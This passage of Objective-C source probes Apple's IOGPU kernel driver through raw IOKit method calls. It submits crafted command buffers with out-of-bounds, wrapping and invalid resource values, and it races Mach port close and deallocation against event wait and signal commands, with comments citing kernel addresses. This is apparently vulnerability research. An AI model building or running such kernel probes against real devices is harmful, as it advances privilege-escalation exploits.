                                            memcpy(cmdData + 0xc8 + 0x2c, &f2c, 4);
                                            uint32_t *c1Counts = (uint32_t *)(cmdData + 0xc8 + 0x34);
                                            c1Counts[15] = 0x100U;
                                        }
                                    }
                                } else if (ctype == 7U) {
                                    // 0xfffffff0083d2bb0 reads 0x9a8B, then 0xfffffff0083d2c88 parses nested 0xc0 descriptor (must have innerType == 1)
                                    uint32_t one = 1U;
                                    uint32_t noRes = 0xffffffffU;
                                    memcpy(cmdData + 0x00, &one, 4);
                                    memcpy(cmdData + 0x24c, &noRes, 4);
                                    memcpy(cmdData + 0x254, &noRes, 4);
                                    memcpy(cmdData + 0x638, &noRes, 4);
                                    memcpy(cmdData + 0x640, &noRes, 4);
                                    uint32_t tgSz = 64U;
                                    uint32_t dims[24] = {
                                        64U, 64U, 1U, 1U,  1U, 1U, 1U, 1U,
                                        1U,  1U,  1U, 1U,  1U, 1U, 1U, 1U,
                                        1U,  1U,  1U, 1U,  8U, 8U, 1U, 1U
                                    };
                                    if (ci == 19) {
                                        memcpy(cmdData + 0x234, &tgSz, 4);
                                        memcpy(cmdData + 0x818, dims, sizeof(dims));
                                        cmdData[0x240] |= 0x01U;
                                        cmdData[0x7b8] |= 0x01U;
                                        cmdData[0x888] |= 0x01U;
                                    }
                                    uint8_t *innerDesc = cmdData + 0x9a8U;
                                    uint32_t innerType = 1U;
                                    uint32_t innerSlice = 0x9a8U;
                                    memcpy(innerDesc + 0x9c, &innerSlice, 4);
                                    memcpy(innerDesc + 0xa0, &innerType, 4);
                                    uint8_t *innerData = innerDesc + 0xc0;
                                    memcpy(innerData + 0x00, &one, 4);
                                    memcpy(innerData + 0x24c, &noRes, 4);
                                    memcpy(innerData + 0x254, &noRes, 4);
                                    memcpy(innerData + 0x638, &noRes, 4);
                                    memcpy(innerData + 0x640, &noRes, 4);
                                    if (ci == 19) {
                                        memcpy(innerData + 0x234, &tgSz, 4);
                                        memcpy(innerData + 0x818, dims, sizeof(dims));
                                        innerData[0x240] |= 0x01U;
                                        innerData[0x7b8] |= 0x01U;
                                        innerData[0x888] |= 0x01U;
                                    }
                                }
                                kEnd = totalBytes;
                                kSeg[0] = 1;
                                kSeg[2] = 1;
                                kSeg[6] = 0;
                                kSeg[7] = kEnd;
                                kSeg[8] = 0;
                                kSeg[11] = 0;
                                if ((ci == 8 || ci == 9 || ci == 11 || ci == 23 || ci == 24 || ci == 25 || ci == 26) && resKr == KERN_SUCCESS && resId != 0) {
                                    kSeg[11] = 1;
                                    uint8_t *rg = (uint8_t *)(kSeg + 12);
                                    uint32_t rId32 = resId;
                                    uint16_t rFlg = 1U;
                                    uint16_t rCnt = 1U;
                                    memcpy(rg + 0x00, &rId32, 4);
                                    memcpy(rg + 0x30, &rFlg, 2);
                                    memcpy(rg + 0x3e, &rCnt, 2);
                                }
                                memcpy(cbIn + 16, &kEnd, 4);
                                uint64_t sc25c[4] = { (uint64_t)qIdTmp, 0, 1, (uint64_t)subHitSz };
                                uint32_t oc25c = 1;
                                uint64_t out25c = 0;
                                kern_return_t r2c = io->callMethod(gpuConn, 25, sc25c, 4, cbIn, subHitSz, &out25c, &oc25c, NULL, NULL);
                                usleep((ctype == 1U || ctype == 6U || ctype == 7U) ? 30000 : 8000);
                                uint32_t newTail = 0;
                                uint32_t nqSt0 = 0xffffffffU, nqSt1 = 0xffffffffU, nqSz0 = 0;
                                uint64_t nqPos = 0;
                                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                    KPReadIODataQueueEntries(nqOut[0], prevTail, &newTail, &nqSz0, &nqSt0, &nqSt1, &nqPos, NULL);
                                }
                                if (createdTmp) {
                                    uint64_t delTmp = (uint64_t)qIdTmp;
                                    io->callMethod(gpuConn, 7, &delTmp, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                }
                                [c2Res addObject:[NSString stringWithFormat:@"%s=0x%x(st=0x%x/0x%x,sz=0x%x,tail=0x%x,nq=0x%llx)",
                                                  c2Names[ci], r2c, nqSt0, nqSt1, nqSz0, newTail, nqPos]];
                            }
                            if (cqTmpIn) free(cqTmpIn);
                        }
                        [c2Res addObject:[NSString stringWithFormat:@"ev26=(s32=0x%x,lu=0x%x,sid=%u,s35=0x%x:0x%x,s36=0x%x:0x%x/id=0x%llx,r2=%u,r3=%u,r4=%u)",
                                          ev32Kr, evLuKr, evSidUsed, evPortKr, evPort26, evPort36Kr, evPort36, evId36, resId2, resId3, resId4]];

                        // 4) IOGPUCommandQueue::processKernelCommand (cmd_id = 2..18) surface matrix
                        if (subHitSz > 0) {
                            const char *kcNames[18] = {
                                "kc_sleep2", "kc_sig3", "kc_wait4", "kc_purge8",
                                "kc_prot9", "kc_rg15", "kc_task14", "kc_upd16_surf",
                                "kc_upd16_anon", "kc_cpy17_s2s", "kc_cpy17_s2a",
                                "kc_upd16_pmwait18", "kc_cpy17_oob",
                                "kc_upd16_wrap", "kc_cpy17_wrap",
                                "kc_cpy17_bad_res", "kc_cpy17_self", "kc_upd16_bad_res"
                            };
                            uint8_t *cqKcIn = (uint8_t *)calloc(1, cqHitSz ? cqHitSz : 0x408);
                            for (int ki = 0; ki < 18; ki++) {
                                uint32_t qIdKc = cqId;
                                BOOL createdKc = NO;
                                if (cqKcIn && cqHitSz >= 0x408) {
                                    uint8_t cqKcOut[16] = {0};
                                    size_t cqKcOutSz = sizeof(cqKcOut);
                                    if (io->callMethod(gpuConn, 6, NULL, 0, cqKcIn, cqHitSz, NULL, NULL, cqKcOut, &cqKcOutSz) == KERN_SUCCESS) {
                                        uint32_t qNew = 0;
                                        memcpy(&qNew, cqKcOut, 4);
                                        if (qNew != 0) {
                                            qIdKc = qNew;
                                            createdKc = YES;
                                            if (nqKr == KERN_SUCCESS && nqId != 0) {
                                                uint64_t snqKc[2] = { (uint64_t)qIdKc, (uint64_t)nqId };
                                                io->callMethod(gpuConn, 24, snqKc, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                            }
                                        }
                                    }
                                }
                                memset((void *)(uintptr_t)cmdShm[0], 0, 0x1000);
                                memset((void *)(uintptr_t)segShm[0], 0, 0x200);
                                uint32_t prevTail = 0;
                                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                    prevTail = ((const volatile uint32_t *)(uintptr_t)nqOut[0])[2];
                                }
                                uint8_t *base = (uint8_t *)(uintptr_t)cmdShm[0];
                                uint32_t kcEnd = 0;
                                if (ki == 0) {
                                    uint32_t id = 2U, sz = 0x10U;
                                    uint64_t ms = 1ULL;
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4); memcpy(base + 8, &ms, 8);
                                    kcEnd = sz;
                                } else if (ki == 1 || ki == 2) {
                                    uint32_t id = (ki == 1) ? 3U : 4U, sz = 0x18U;
                                    uint32_t pt = evPort36;
                                    uint64_t val = 10ULL;
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4);
                                    memcpy(base + 8, &pt, 4); memcpy(base + 0x10, &val, 8);
                                    kcEnd = sz;
                                } else if (ki == 3) {
                                    // cmd_id=8: kIOGPUKernelCommandPurgeResources (+8=count, +0xc=resId[])
                                    uint32_t id = 8U, sz = 0x10U, cnt = 1U, r0 = resId3 ? resId3 : resId;
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4);
                                    memcpy(base + 8, &cnt, 4); memcpy(base + 12, &r0, 4);
                                    kcEnd = sz;
                                } else if (ki == 4) {
                                    // cmd_id=9: kIOGPUKernelCommandSetProtectionOptions (+8=opts < 0x10)
                                    uint32_t id = 9U, sz = 0x10U;
                                    uint64_t opts = 0ULL;
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4); memcpy(base + 8, &opts, 8);
                                    kcEnd = sz;
                                } else if (ki == 5) {
                                    // cmd_id=15: SetResourceGroups requires resType == 3 (resId4)
                                    uint32_t id = 15U, sz = 0xacU, cnt = 1U, r0 = resId4 ? resId4 : resId;
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4);
                                    memcpy(base + 8, &cnt, 4); memcpy(base + 12, &r0, 4);
                                    kcEnd = sz;
                                } else if (ki == 6) {
                                    // cmd_id=14: kIOGPUKernelCommandResponsibleTaskIDs (+8=count, +0xc=pid32[])
                                    uint32_t id = 14U, sz = 0x10U, cnt = 1U, pid32 = (uint32_t)getpid();
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4);
                                    memcpy(base + 8, &cnt, 4); memcpy(base + 12, &pid32, 4);
                                    kcEnd = sz;
                                } else if (ki == 7 || ki == 8 || ki == 13 || ki == 17) {
                                    // cmd_id=16: UpdateMappings (+8=optional srcResID, +0xc=required dstResID, +0x10=count, +0x14=entries[])
                                    uint32_t id = 16U, sz = 0x24U;
                                    uint32_t src = (ki == 8) ? resId : 0U;
                                    uint32_t dst = (ki == 17) ? 0xdeadbeefU : ((ki == 8) ? (resId3 ? resId3 : resId) : resId);
                                    uint32_t cnt = 1U;
                                    uint32_t e[4] = { 1U, 0U, (ki == 13) ? 0x100U : 1U, (ki == 13) ? 0xffffff80U : 0U };
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4);
                                    memcpy(base + 8, &src, 4); memcpy(base + 12, &dst, 4);
                                    memcpy(base + 16, &cnt, 4); memcpy(base + 20, e, sizeof(e));
                                    kcEnd = sz;
                                } else if (ki == 9 || ki == 10 || ki == 12 || ki == 14 || ki == 15 || ki == 16) {
                                    // cmd_id=17: CopyMappings (+8=srcResID, +0xc=dstResID, +0x10=count, +0x14=entries[flags,srcOff,count,dstOff])
                                    uint32_t id = 17U, sz = 0x24U;
                                    uint32_t src = (ki == 15) ? 0xdeadbeefU : resId;
                                    uint32_t dst = (ki == 16) ? resId : ((ki == 9 || ki == 15) ? (resId2 ? resId2 : resId) : (resId3 ? resId3 : resId));
                                    uint32_t cnt = 1U;
                                    uint32_t e[4] = {
                                        1U,
                                        (ki == 12) ? 0x100U : ((ki == 14) ? 0xfffffff0U : 0U),
                                        (ki == 12) ? 0x100U : ((ki == 14) ? 0x20U : 1U),
                                        0U
                                    };
                                    memcpy(base + 0, &id, 4); memcpy(base + 4, &sz, 4);
                                    memcpy(base + 8, &src, 4); memcpy(base + 12, &dst, 4);
                                    memcpy(base + 16, &cnt, 4); memcpy(base + 20, e, sizeof(e));
                                    kcEnd = sz;
                                } else {
                                    // Chain cmd_id=16 (UpdateMappings, +8=0, +0xc=dst) + cmd_id=18 (PostMappingWaitEvent)
                                    uint32_t id1 = 16U, sz1 = 0x24U;
                                    uint32_t src1 = 0U, dst1 = resId2 ? resId2 : (resId3 ? resId3 : resId), cnt = 1U;
                                    uint32_t e[4] = { 1U, 0U, 1U, 0U };
                                    memcpy(base + 0, &id1, 4); memcpy(base + 4, &sz1, 4);
                                    memcpy(base + 8, &src1, 4); memcpy(base + 12, &dst1, 4);
                                    memcpy(base + 16, &cnt, 4); memcpy(base + 20, e, sizeof(e));
                                    uint32_t id2 = 18U, sz2 = 0x18U, pt = evPort36;
                                    uint64_t val = 11ULL;
                                    memcpy(base + sz1 + 0, &id2, 4); memcpy(base + sz1 + 4, &sz2, 4);
                                    memcpy(base + sz1 + 8, &pt, 4); memcpy(base + sz1 + 16, &val, 8);
                                    kcEnd = sz1 + sz2;
                                }
                                // 0xfffffff009d68bec: seg[3] = 0xC0000001 (bit31=end, bit30|1=kernelCmdPairs), seg[2]=pairCount, seg[4..5]=[start,end]
                                kSeg[0] = 1;
                                kSeg[1] = 0;
                                kSeg[2] = 1U;
                                kSeg[3] = 0xC0000001U;
                                kSeg[4] = 0U;
                                kSeg[5] = kcEnd;
                                memcpy(cbIn + 16, &kcEnd, 4);
                                uint64_t sc25k[4] = { (uint64_t)qIdKc, 0, 1, (uint64_t)subHitSz };
                                uint32_t oc25k = 1;
                                uint64_t out25k = 0;
                                kern_return_t r2k = io->callMethod(gpuConn, 25, sc25k, 4, cbIn, subHitSz, &out25k, &oc25k, NULL, NULL);
                                usleep(15000);
                                uint32_t newTail = 0;
                                uint32_t kSt0 = 0xffffffffU, kSt1 = 0xffffffffU;
                                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                    KPReadIODataQueueEntries(nqOut[0], prevTail, &newTail, NULL, &kSt0, &kSt1, NULL, NULL);
                                }
                                if (createdKc) {
                                    uint64_t delKc = (uint64_t)qIdKc;
                                    io->callMethod(gpuConn, 7, &delKc, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                }
                                [kcRes addObject:[NSString stringWithFormat:@"%s=0x%x(st=0x%x/0x%x,tail=0x%x)",
                                                  kcNames[ki], r2k, kSt0, kSt1, newTail]];
                            }
                            if (cqKcIn) free(cqKcIn);
                        }
                        // 5) IOSurfaceSharedEvent (sel=36) close/dealloc isolation vs IOGPU cmd_id=3 (signal) & cmd_id=4 (wait)
                        // Modes: 0..5=sig+close+dealloc, 6..11=wait+closeOnly, 12..17=wait+deallocOnly, 18..19=waitAlive(ctrl), 20..22=wait+sig+closeOnly, 23..25=wait+sig+deallocOnly, 26..27=wait0+close/dealloc
                        int ev36SigOk = 0, ev36SigNz = 0, ev36WClsOk = 0, ev36WClsNz = 0, ev36WDeaOk = 0, ev36WDeaNz = 0, ev36WLiveNz = 0;
                        int ev36SwClsOk = 0, ev36SwClsNz = 0, ev36SwDeaOk = 0, ev36SwDeaNz = 0, ev36W0Nz = 0;
                        uint32_t ev36SigFirstNz = 0, ev36WClsFirstNz = 0, ev36WDeaFirstNz = 0, ev36WLiveFirstNz = 0, ev36SwClsFirstNz = 0, ev36SwDeaFirstNz = 0, ev36W0FirstNz = 0;
                        mach_port_urefs_t ev36RefPre = 0, ev36RefPostSub = 0, ev36RefPostCls = 0;
                        mach_port_urefs_t ev36DeaPre = 0, ev36DeaPost = 0;
                        uint32_t ev36TwoQSt = 0, ev36TwoQRevSt = 0;
                        kern_return_t ev36TwoQKr = KERN_FAILURE, ev36TwoQRevKr = KERN_FAILURE;
                        if (subHitSz > 0 && srS_ac) {
                            dispatch_queue_t ev36Q = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                            dispatch_group_t ev36Grp = dispatch_group_create();
                            uint8_t *cq36In = (uint8_t *)calloc(1, cqHitSz ? cqHitSz : 0x408);
                            const int e36Delays[6] = { 0, 1, 2, 5, 10, 20 };
                            for (int e36i = 0; e36i < 28; e36i++) {
                                kp_io_connect_t ev36Conn = 0;
                                if (io->serviceOpen(srS_ac, mach_task_self(), 0, &ev36Conn) != KERN_SUCCESS || !ev36Conn) continue;
                                uint64_t s36i = 0ULL, s36o[2] = {0, 0};
                                uint32_t s36oc = 2;
                                kern_return_t s36r = io->callMethod(ev36Conn, 36, &s36i, 1, NULL, 0, s36o, &s36oc, NULL, NULL);
                                if (s36r != KERN_SUCCESS || !s36o[0]) {
                                    io->serviceClose(ev36Conn);
                                    continue;
                                }
                                uint32_t qId36 = cqId;
                                BOOL created36 = NO;
                                if (cq36In && cqHitSz >= 0x408) {
                                    uint8_t cq36Out[16] = {0};
                                    size_t cq36OutSz = sizeof(cq36Out);
                                    if (io->callMethod(gpuConn, 6, NULL, 0, cq36In, cqHitSz, NULL, NULL, cq36Out, &cq36OutSz) == KERN_SUCCESS) {
                                        uint32_t qn = 0;
                                        memcpy(&qn, cq36Out, 4);
                                        if (qn != 0) {
                                            qId36 = qn;
                                            created36 = YES;
                                            if (nqKr == KERN_SUCCESS && nqId != 0) {
                                                uint64_t snq36[2] = { (uint64_t)qId36, (uint64_t)nqId };
                                                io->callMethod(gpuConn, 24, snq36, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                            }
                                        }
                                    }
                                }
                                memset((void *)(uintptr_t)cmdShm[0], 0, 0x1000);
                                memset((void *)(uintptr_t)segShm[0], 0, 0x200);
                                uint32_t prevTail36 = (nqKr == KERN_SUCCESS && nqOut[0]) ? ((const volatile uint32_t *)(uintptr_t)nqOut[0])[2] : 0;
                                uint8_t *b36 = (uint8_t *)(uintptr_t)cmdShm[0];
                                BOOL isWait = (e36i >= 6);
                                BOOL isSwRace = (e36i >= 20 && e36i < 26);
                                BOOL isW0 = (e36i >= 26);
                                BOOL doClose = (e36i < 12) || (e36i >= 20 && e36i < 23) || (e36i == 26);
                                BOOL doDealloc = (e36i < 6) || (e36i >= 12 && e36i < 18) || (e36i >= 23 && e36i < 26) || (e36i == 27);
                                uint32_t id3 = isWait ? 4U : 3U, sz3 = 0x18U, pt36 = (uint32_t)(s36o[0] & 0xffffffffULL);
                                if (e36i == 6) mach_port_get_refs(mach_task_self(), (mach_port_name_t)pt36, MACH_PORT_RIGHT_SEND, &ev36RefPre);
                                if (e36i == 12) mach_port_get_refs(mach_task_self(), (mach_port_name_t)pt36, MACH_PORT_RIGHT_SEND, &ev36DeaPre);
                                uint64_t val36 = (e36i == 19 || isW0) ? 0ULL : 10ULL;
                                memcpy(b36 + 0, &id3, 4); memcpy(b36 + 4, &sz3, 4);
                                memcpy(b36 + 8, &pt36, 4); memcpy(b36 + 0x10, &val36, 8);
                                if (isSwRace) {
                                    uint32_t sigId = 3U; uint64_t sigVal = 10ULL;
                                    memcpy(b36 + 0x18 + 0, &sigId, 4); memcpy(b36 + 0x18 + 4, &sz3, 4);
                                    memcpy(b36 + 0x18 + 8, &pt36, 4); memcpy(b36 + 0x18 + 0x10, &sigVal, 8);
                                    uint32_t totSz3 = sz3 * 2U;
                                    kSeg[0] = 1; kSeg[1] = 0; kSeg[2] = 1U; kSeg[3] = 0xC0000001U; kSeg[4] = 0U; kSeg[5] = totSz3;
                                    memcpy(cbIn + 16, &totSz3, 4);
                                } else {
                                    kSeg[0] = 1; kSeg[1] = 0; kSeg[2] = 1U; kSeg[3] = 0xC0000001U; kSeg[4] = 0U; kSeg[5] = sz3;
                                    memcpy(cbIn + 16, &sz3, 4);
                                }
                                __block atomic_int ev36Gate = 0;
                                __block kern_return_t ev36SubKr = KERN_FAILURE;
                                dispatch_group_async(ev36Grp, ev36Q, ^{
                                    uint64_t sc36[4] = { (uint64_t)qId36, 0, 1, (uint64_t)subHitSz };
                                    uint32_t oc36 = 1; uint64_t out36 = 0;
                                    atomic_store_explicit(&ev36Gate, 1, memory_order_release);
                                    while (atomic_load_explicit(&ev36Gate, memory_order_acquire) < 2) {}
                                    ev36SubKr = io->callMethod(gpuConn, 25, sc36, 4, cbIn, subHitSz, &out36, &oc36, NULL, NULL);
                                });
                                while (atomic_load_explicit(&ev36Gate, memory_order_acquire) < 1) {}
                                atomic_store_explicit(&ev36Gate, 2, memory_order_release);
                                int e36Delay = e36Delays[e36i % 6];
                                if (e36Delay > 0 && (doClose || doDealloc)) usleep((useconds_t)e36Delay);
                                if (doClose) io->serviceClose(ev36Conn);
                                if (doDealloc) mach_port_deallocate(mach_task_self(), (mach_port_name_t)pt36);
                                dispatch_group_wait(ev36Grp, DISPATCH_TIME_FOREVER);
                                if (e36i == 6) {
                                    mach_port_get_refs(mach_task_self(), (mach_port_name_t)pt36, MACH_PORT_RIGHT_SEND, &ev36RefPostSub);
                                }
                                if (e36i == 12) {
                                    mach_port_get_refs(mach_task_self(), (mach_port_name_t)pt36, MACH_PORT_RIGHT_SEND, &ev36DeaPost);
                                }
                                usleep(5000);
                                if (ev36SubKr == KERN_SUCCESS) {
                                    if (!isWait) ev36SigOk++;
                                    else if (e36i < 12) ev36WClsOk++;
                                    else if (e36i < 18) ev36WDeaOk++;
                                    else if (e36i >= 20 && e36i < 23) ev36SwClsOk++;
                                    else if (e36i >= 23 && e36i < 26) ev36SwDeaOk++;
                                }
                                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                    uint32_t st36 = 0;
                                    KPReadIODataQueueEntries(nqOut[0], prevTail36, NULL, NULL, &st36, NULL, NULL, NULL);
                                    if (st36 != 0) {
                                        if (!isWait) { if (ev36SigNz == 0) ev36SigFirstNz = st36; ev36SigNz++; }
                                        else if (e36i < 12) { if (ev36WClsNz == 0) ev36WClsFirstNz = st36; ev36WClsNz++; }
                                        else if (e36i < 18) { if (ev36WDeaNz == 0) ev36WDeaFirstNz = st36; ev36WDeaNz++; }
                                        else if (e36i < 20) { if (ev36WLiveNz == 0) ev36WLiveFirstNz = st36; ev36WLiveNz++; }
                                        else if (e36i < 23) { if (ev36SwClsNz == 0) ev36SwClsFirstNz = st36; ev36SwClsNz++; }
                                        else if (e36i < 26) { if (ev36SwDeaNz == 0) ev36SwDeaFirstNz = st36; ev36SwDeaNz++; }
                                        else { if (ev36W0Nz == 0) ev36W0FirstNz = st36; ev36W0Nz++; }
                                    }
                                }
                                if (!doClose) io->serviceClose(ev36Conn);
                                if (e36i == 6) {
                                    mach_port_get_refs(mach_task_self(), (mach_port_name_t)pt36, MACH_PORT_RIGHT_SEND, &ev36RefPostCls);
                                }
                                if (!doDealloc) mach_port_deallocate(mach_task_self(), (mach_port_name_t)pt36);
                                if (created36) {
                                    uint64_t dq36 = (uint64_t)qId36;
                                    io->callMethod(gpuConn, 7, &dq36, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                }
                            }
                            // Cross-queue wait+signal check on a single sel=36 port (qA waits val=10, qB signals val=10)
                            kp_io_connect_t tqEvConn = 0;
                            if (cq36In && cqHitSz >= 0x408 && io->serviceOpen(srS_ac, mach_task_self(), 0, &tqEvConn) == KERN_SUCCESS && tqEvConn) {
                                uint64_t tqIn = 0, tqOut[2] = {0, 0}; uint32_t tqOc = 2;
                                if (io->callMethod(tqEvConn, 36, &tqIn, 1, NULL, 0, tqOut, &tqOc, NULL, NULL) == KERN_SUCCESS && tqOut[0]) {
                                    uint32_t tqPt = (uint32_t)(tqOut[0] & 0xffffffffULL);
                                    uint32_t qB = 0;
                                    uint8_t cqBOut[16] = {0}; size_t cqBOutSz = sizeof(cqBOut);
                                    if (io->callMethod(gpuConn, 6, NULL, 0, cq36In, cqHitSz, NULL, NULL, cqBOut, &cqBOutSz) == KERN_SUCCESS) {
                                        memcpy(&qB, cqBOut, 4);
                                        if (qB != 0 && nqKr == KERN_SUCCESS && nqId != 0) {
                                            uint64_t snqB[2] = { (uint64_t)qB, (uint64_t)nqId };
                                            io->callMethod(gpuConn, 24, snqB, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                        }
                                    }
                                    if (qB != 0) {
                                        uint32_t tqPrev = (nqKr == KERN_SUCCESS && nqOut[0]) ? ((const volatile uint32_t *)(uintptr_t)nqOut[0])[2] : 0;
                                        uint8_t *bTq = (uint8_t *)(uintptr_t)cmdShm[0];
                                        memset(bTq, 0, 0x1000);
                                        memset((void *)(uintptr_t)segShm[0], 0, 0x400);
                                        uint32_t wId = 4U, sId = 3U, szTq = 0x18U; uint64_t tqVal = 10ULL;
                                        // qA WaitForEvent(10) at cmdOff=0x000, segOff=0x000
                                        memcpy(bTq + 0, &wId, 4); memcpy(bTq + 4, &szTq, 4);
                                        memcpy(bTq + 8, &tqPt, 4); memcpy(bTq + 0x10, &tqVal, 8);
                                        kSeg[0] = 1; kSeg[1] = 0; kSeg[2] = 1U; kSeg[3] = 0xC0000001U; kSeg[4] = 0U; kSeg[5] = szTq;
                                        memcpy(cbIn + 16, &szTq, 4);
                                        uint64_t scTqW[4] = { (uint64_t)cqId, 0, 1, (uint64_t)subHitSz };
                                        uint32_t ocTq = 1; uint64_t outTq = 0;
                                        ev36TwoQKr = io->callMethod(gpuConn, 25, scTqW, 4, cbIn, subHitSz, &outTq, &ocTq, NULL, NULL);
                                        // qB SignalEvent(10) at isolated cmdOff=0x200, segOff=0x100
                                        memcpy(bTq + 0x200 + 0, &sId, 4); memcpy(bTq + 0x200 + 4, &szTq, 4);
                                        memcpy(bTq + 0x200 + 8, &tqPt, 4); memcpy(bTq + 0x200 + 0x10, &tqVal, 8);
                                        uint32_t *kSegB = (uint32_t *)((uint8_t *)(uintptr_t)segShm[0] + 0x100);
                                        kSegB[0] = 1; kSegB[1] = 0; kSegB[2] = 1U; kSegB[3] = 0xC0000001U; kSegB[4] = 0x200U; kSegB[5] = szTq;
                                        uint8_t *cbInB = (uint8_t *)calloc(1, subHitSz);
                                        if (cbInB) {
                                            memcpy(cbInB, cbIn, subHitSz);
                                            uint32_t segOffB = 0x100U, cmdEndB = 0x200U + szTq;
                                            memcpy(cbInB + 12, &segOffB, 4);
                                            memcpy(cbInB + 16, &cmdEndB, 4);
                                            uint64_t scTqS[4] = { (uint64_t)qB, 0, 1, (uint64_t)subHitSz };
                                            ocTq = 1;
                                            io->callMethod(gpuConn, 25, scTqS, 4, cbInB, subHitSz, &outTq, &ocTq, NULL, NULL);
                                            usleep(8000);
                                            if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                                KPReadIODataQueueEntries(nqOut[0], tqPrev, NULL, NULL, &ev36TwoQSt, NULL, NULL, NULL);
                                            }
                                            // Reverse order on separate port: SignalEvent(10) first, then WaitForEvent(10)
                                            uint64_t tqIn2 = 0, tqOut2[2] = {0, 0}; uint32_t tqOc2 = 2;
                                            if (io->callMethod(tqEvConn, 36, &tqIn2, 1, NULL, 0, tqOut2, &tqOc2, NULL, NULL) == KERN_SUCCESS && tqOut2[0]) {
                                                uint32_t tqPt2 = (uint32_t)(tqOut2[0] & 0xffffffffULL);
                                                uint32_t tqPrev2 = (nqKr == KERN_SUCCESS && nqOut[0]) ? ((const volatile uint32_t *)(uintptr_t)nqOut[0])[2] : 0;
                                                memcpy(bTq + 0x200 + 8, &tqPt2, 4);
                                                memcpy(bTq + 8, &tqPt2, 4);
                                                io->callMethod(gpuConn, 25, scTqS, 4, cbInB, subHitSz, &outTq, &ocTq, NULL, NULL);
                                                usleep(2000);
                                                ev36TwoQRevKr = io->callMethod(gpuConn, 25, scTqW, 4, cbIn, subHitSz, &outTq, &ocTq, NULL, NULL);
                                                usleep(8000);
                                                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                                    KPReadIODataQueueEntries(nqOut[0], tqPrev2, NULL, NULL, &ev36TwoQRevSt, NULL, NULL, NULL);
                                                }
                                                mach_port_deallocate(mach_task_self(), (mach_port_name_t)tqPt2);
                                            }
                                            free(cbInB);
                                        }
                                        uint64_t dqB = (uint64_t)qB;
                                        io->callMethod(gpuConn, 7, &dqB, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                    }
                                    mach_port_deallocate(mach_task_self(), (mach_port_name_t)tqPt);
                                }
                                io->serviceClose(tqEvConn);
                            }
                            if (cq36In) free(cq36In);
                        }
                        [kcRes addObject:[NSString stringWithFormat:@"ev36_race=(sig=%d/nz=%d:0x%x,wCls=%d/nz=%d:0x%x,wDea=%d/nz=%d:0x%x,wLive=%d:0x%x,swCls=%d/nz=%d:0x%x,swDea=%d/nz=%d:0x%x,w0=%d:0x%x,refs=%u->%u->%u,dRefs=%u->%u,twoQ=0x%x:0x%x,twoQR=0x%x:0x%x)",
                                          ev36SigOk, ev36SigNz, ev36SigFirstNz,
                                          ev36WClsOk, ev36WClsNz, ev36WClsFirstNz,
                                          ev36WDeaOk, ev36WDeaNz, ev36WDeaFirstNz,
                                          ev36WLiveNz, ev36WLiveFirstNz,
                                          ev36SwClsOk, ev36SwClsNz, ev36SwClsFirstNz,
                                          ev36SwDeaOk, ev36SwDeaNz, ev36SwDeaFirstNz,
                                          ev36W0Nz, ev36W0FirstNz,
                                          (unsigned)ev36RefPre, (unsigned)ev36RefPostSub, (unsigned)ev36RefPostCls,
                                          (unsigned)ev36DeaPre, (unsigned)ev36DeaPost,
                                          (unsigned)ev36TwoQKr, ev36TwoQSt,
                                          (unsigned)ev36TwoQRevKr, ev36TwoQRevSt]];
                        if (srEvConn) {
                            io->serviceClose(srEvConn);
                        }
                        if (evPort26 != 0) {
                            mach_port_deallocate(mach_task_self(), (mach_port_t)evPort26);
                        }
                        if (evPort36 != 0) {
                            mach_port_deallocate(mach_task_self(), (mach_port_t)evPort36);
                        }
                        if (evFreshSurf) CFRelease(evFreshSurf);
                        free(cbIn);
                    }
                    if (nqKr == KERN_SUCCESS && nqOut[0]) {
                        const uint64_t *nqp = (const uint64_t *)(uintptr_t)nqOut[0];
                        nqQ0 = nqp[0]; nqQ1 = nqp[1]; nqQ2 = nqp[2];
                    }
                    uint32_t o1 = 0, o2 = 0;
                    KPQueryRegionTopObjID((vm_address_t)cmdShm[0], &o1, NULL);
                    KPQueryRegionTopObjID((vm_address_t)segShm[0], &o2, NULL);
                    KPReleaseIOGPUShmem(io, gpuConn, (vm_address_t)cmdShm[0], cmdShm[1], 0x4000, o1);
                    KPReleaseIOGPUShmem(io, gpuConn, (vm_address_t)segShm[0], segShm[1], 0x4000, o2);
                }
                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                    KPQueryRegionTopObjID((vm_address_t)nqOut[0], NULL, &nqRegSz);
                }
                if (nqKr == KERN_SUCCESS && nqId != 0) {
                    uint64_t delNqSc = (uint64_t)nqId;
                    io->callMethod(gpuConn, 15, &delNqSc, 1, NULL, 0, NULL, NULL, NULL, NULL);
                }
                if (resKr4 == KERN_SUCCESS && resId4 != 0) {
                    uint64_t delRes4 = (uint64_t)resId4;
                    io->callMethod(gpuConn, 9, &delRes4, 1, NULL, 0, NULL, NULL, NULL, NULL);
                }
                if (resKr3 == KERN_SUCCESS && resId3 != 0) {
                    uint64_t delRes3 = (uint64_t)resId3;
                    io->callMethod(gpuConn, 9, &delRes3, 1, NULL, 0, NULL, NULL, NULL, NULL);
                }
                if (resKr2 == KERN_SUCCESS && resId2 != 0) {
                    uint64_t delRes2 = (uint64_t)resId2;
                    io->callMethod(gpuConn, 9, &delRes2, 1, NULL, 0, NULL, NULL, NULL, NULL);
                }
                if (resKr == KERN_SUCCESS && resId != 0) {
                    uint64_t delResSc = (uint64_t)resId;
                    io->callMethod(gpuConn, 9, &delResSc, 1, NULL, 0, NULL, NULL, NULL, NULL);
                }
